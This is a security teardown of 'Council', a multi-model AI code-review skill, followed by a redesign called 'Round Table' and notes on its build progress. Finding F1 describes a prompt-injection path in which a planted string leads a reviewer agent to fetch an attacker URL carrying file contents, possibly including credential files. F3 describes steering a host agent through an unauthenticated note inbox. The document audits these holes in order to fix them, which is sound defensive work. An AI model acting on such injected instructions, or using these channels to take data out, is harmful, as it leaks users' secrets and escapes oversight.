# Council teardown → Round Table design

Source: github.com/chaseai-yt/council @ e254e9c (2026-12-16), MIT (portions © Matt Pocock, MIT — keep both notices if code is reused).
Local test run: 157 tests, all pass (1 skipped), Python 3.13, Linux.

## What Council is

A Claude Code / Codex / Antigravity *skill* (markdown instructions) plus ~2,900 lines of stdlib Python that shells out to the vendors' subscription CLIs (`claude`, `codex`, `agy`).

| Piece | Lines | Job |
|---|---|---|
| `SKILL.md` + `levels/*.md` + `seats/*.md` | ~650 | Prompt-level protocol: Ask → Back-and-forth → Hand-off → Loop |
| `scripts/ask.py` | 1,061 | Free-form runner: one brief → one guest, resumable sessions, write-folder confinement |
| `scripts/runner.py` | 1,006 | Plan-bound runner: structured review (JSON schema), build in clean checkout, inspection bound to a diff snapshot |
| `scripts/watch.py` + `challenge.py` + `watch/` | ~1,440 | Local web viewer ("Council Live"), user notes, on-demand "challenge" reviewer |

Core ideas worth keeping:
1. **Cross-family review** — reviewer is a different model family from the author.
2. **Blind first round** — reviewer never sees the host's answer.
3. **Capability limits via CLI flags, not prompt pleas** (`-s read-only`, `--tools`, `--strict-mcp-config`, per-run permission files).
4. **Approval bound to bytes** — plan SHA-256 and a diff/file-hash snapshot; any change invalidates approval; resumed session ID must match.
5. **Structured review contract** — verdict ∈ {APPROVED, REVISE, BLOCKED}; APPROVED can't carry high/medium findings; coverage + limitations required.
6. **Builder never inspects its own build.**

## Findings (most severe first)

### F1 — HIGH (security/PHI): "read-only" reviewers have a network egress channel
`ask.py` read rounds allow `WebFetch`/`WebSearch` (Claude, L567-568) and `read_url(*)` (Gemini, L405-408); Codex keeps built-in web search. A prompt-injection string in any file the reviewer reads can make it fetch `https://attacker/?d=<contents>`. README claims a reviewer "has nothing it could send" — a GET URL is a send. Codex's read-only sandbox also does not path-restrict reads (assumption to verify: it can read `~/.ssh`, `~/.aws`), so the data reachable for exfil is not limited to the project.
**Fix:** reviews default to network-off; web research is a separate, explicit "research" round that gets no repo access.

### F2 — HIGH (HIPAA): no data-egress control
Briefs, full plans and full diffs go to OpenAI, Google and Anthropic consumer/subscription endpoints. No secret scan, no PHI scan, no per-provider BAA allowlist. Antigravity was validated on a *personal Google AI plan*. For a covered entity this is an unapproved disclosure path.
**Fix:** pre-flight scanner (secrets + PHI patterns + `.roundtableignore`) that blocks or redacts; providers carry a `baa: true|false` flag and PHI-scope repos refuse non-BAA providers. Prefer API routes with BAAs (Bedrock / Vertex / Azure OpenAI) over consumer CLIs.

### F3 — MEDIUM (security): unauthenticated file inbox is treated as user instructions to a privileged host
`take_notes()` reads any `*.md` in `~/.council/rooms/<room>/inbox/` and the skill tells the host to treat them as user messages. Any local process — or a guest in an `--own` / `--allow shell` write round, whose shell is not confined — can drop a file there and steer the host agent (which has full repo + connector access). Viewer POSTs are token-protected; the filesystem path is not.
**Fix:** HMAC-sign notes with a per-session key held by the viewer process; host rejects unsigned notes.

### F4 — MEDIUM (privacy/SOC 2): run records are world-readable and kept forever
`ask.py` creates run folders with default umask → `0755` dirs / `0644` files (verified); they hold full briefs, answers and event streams. `runner.py` uses `mkdtemp` (`0700`) — inconsistent. No retention or purge. `GET /api/room` has no token, so any local user can read rooms on a shared host.
**Fix:** `0700`/`0600` everywhere, TTL purge, token on GET too, optional encryption at rest.

### F5 — HIGH (product gap for issue-finding): one reviewer, prose comparison
Multi-model is opt-in ("ask both") and the merge is the host comparing prose. No parallel fan-out, no de-duplication, no agreement scoring, no cross-verification of one model's findings by another. For "find issues with multiple models" this is the core missing piece.

### F6 — HIGH (correctness): findings are never machine-verified
Finding schema = `id, severity, path, evidence, fix`. No line range, quoted snippet, category, confidence or repro. Nothing checks the path exists or the cited code is real; hallucinated findings reach the host with the same weight as real ones.
**Fix:** require `path`, `line_start/end`, `quote`; runner verifies the quote occurs at those lines (fuzzy) and drops/flags unanchored findings before anyone reads them.

### F7 — MEDIUM (maintainability): two runners, two divergent CLI policies
`ask.py` and `runner.py` each build CLI arguments with different flags for the same seat (e.g. Claude: `--setting-sources ""` vs `--safe-mode`; Gemini permission sets differ). Security posture drifts per path. Also relies on undocumented internals (Codex rollout files, `agy` stream-json shapes) and pinned model names.
**Fix:** one provider adapter per family, one policy object (`read | build | research`) mapped to flags in one place, contract tests per adapter.

### F8 — MEDIUM (performance/cost): repeated probing and unbounded prompts
`seats_report()` spawns ~6 subprocesses (version + login per CLI, 20–30 s timeouts each) on first Ask and on every viewer challenge. Inspection prompt inlines the full diff + plan with no size cap or chunking → context overflow and wasted tokens on large PRs. No token/cost budget per run (only Claude reports cost).
**Fix:** cached probe with TTL; diff chunking by file/hunk with a token budget; per-run and per-provider cost caps.

### F9 — LOW: no CI / PR / tracker integration
Everything is interactive and subscription-CLI based. No SARIF, no GitHub PR review comments, no Jira output, no headless CI mode.

Verified OK: viewer escapes model output before adding `<strong>`/`<code>` (no XSS found); POSTs need token + localhost Host/Origin; challenge offers are single-use and time-bound; approvals are byte-bound.

## Round Table — proposed design

**Purpose:** find real issues in a diff/PR/plan by running several model families blind and in parallel, then verifying and merging their findings.

Pipeline:
1. **Scope** — diff (git base..head), plan file, or paths. Chunk by file/hunk to a token budget.
2. **Egress gate** — secret + PHI scan, ignore file, provider BAA check. Block or redact; log decision.
3. **Fan-out (blind, parallel)** — N reviewers (default 3 families), each with read-only, network-off policy and a role lens (security, correctness, performance) optionally rotated.
4. **Anchor check** — machine-verify each finding's path/lines/quote against the repo; drop or flag unanchored.
5. **Cluster** — de-duplicate across reviewers (same file + overlapping lines + semantic similarity) → one issue with `found_by: [models]`.
6. **Cross-examine** — each cluster found by only one model goes to a different family to confirm/refute with evidence (the Council "challenge", made systematic).
7. **Adjudicate** — host (or rules) assigns final severity; agreement count + cross-exam result → confidence.
8. **Report** — Markdown, SARIF, GitHub PR review comments, Jira-ready tickets; signed run record.
9. **Learn** — record accepted/rejected per finding → per-model precision by category, used to weight future runs.

Keep from Council: flag-enforced capability limits, byte-bound approvals, blind round, "builder never inspects", structured verdict rules, fake-CLI test harness.

## Build plan (independent chunks, no handoffs)

Each chunk owns its own module and tests against a frozen interface (`Finding`, `ReviewRequest`, `ProviderAdapter` dataclasses defined first in a tiny `core/` package that every chunk imports read-only).

- **A. Provider adapters** — Claude, Codex, Gemini (CLI) + Bedrock/Vertex/Azure OpenAI (API). One policy→flags map. Contract tests with fake CLIs/HTTP.
- **B. Egress gate** — secret/PHI scanners, ignore file, BAA allowlist, redaction, decision log.
- **C. Scoper** — git diff snapshot (reuse Council's `snapshot()` approach), hunk chunking, token budgeting.
- **D. Anchor verifier + clusterer** — quote/line verification, dedupe, confidence scoring.
- **E. Orchestrator** — parallel fan-out, timeouts, cost caps, cross-exam round, signed run record (0700/0600, TTL purge).
- **F. Reporters** — Markdown, SARIF, GitHub PR comments, Jira.
- **G. Skill + viewer** — SKILL.md for Claude Code/Codex; optional viewer with authenticated GET/POST and signed notes.

## Status — v1.0.0 built 2026-12-16

Decisions (Chris): repos hold no PHI, so no BAA gating; use the cheapest and best option, which is subscription CLIs (no API spend); full Council parity plus the improvements; outputs go through pluggable connectors (GitHub, Jira, others). Repo: charley4805/round-table (Claude's GitHub App has no push access yet; delivered as a zip with history).

Added on 2026-12-16 (commit ddfd910): a context controller (`context.py`: repo map cached by file content, callers of touched symbols and files on the same risky surface, risk ordering, omitted files reported), a memory agent (`memory.py`: learns only from dispositions; conventions, lessons, blind spots, non-issues, scenario wins; capped and secret-scanned; `evaluate` suspends entries that lower precision; the models are not retrained, their briefs improve), and a test-case agent (`table.py scenarios`: blind multi-family scenario design, org-format report with Gherkin and skeletons, opt-in run in a stripped scratch copy). 209 tests pass. Next independent chunks: D shared per-family launch code, E viewer support for table runs, F CI GitHub Action with API keys in Actions secrets, G running generated tests inside the Codex sandbox.

Chunks D–G done (commit bf8f0ba, 217 tests): D `providers.py`, one isolation policy for both runners, with a contract test across every read path (this fixed a bug inherited from Council: plan-bound Codex runs left `multi_agent`, `computer_use` and `browser_use` on); E table and scenario results now appear in Round Table Live rooms; F a composite GitHub Action (`action.yml`) plus `examples/round-table-pr.yml` and `table.py gate`, with API keys from Actions secrets, `pull_request` only, and actionlint clean; G generated tests run in a locked, network-off Codex sandbox, with results read from the CLI event log (exact command match only). Codex shells now get a core-only environment in reads, locked rounds and plan reviews. What's left needs the real CLIs: the live checks listed in VALIDATION.md, the Action on a real PR, and pushing (the Claude GitHub App has no access to the repo).

Built: F1, F3, F4, F5, F6 and F8 fixed. F2 reduced to a secret scan plus `.roundtableignore`. F7 partly done: the network policy is shared between runners, and the per-family adapters are still separate. F9 done: SARIF, GitHub PR review, Jira, webhook and command connectors. 195 tests pass with fake CLIs. Live checks still to run are listed in VALIDATION.md (Codex `web_search="disabled"`, Claude deny-read, the table on a real PR, real GitHub and Jira posts).
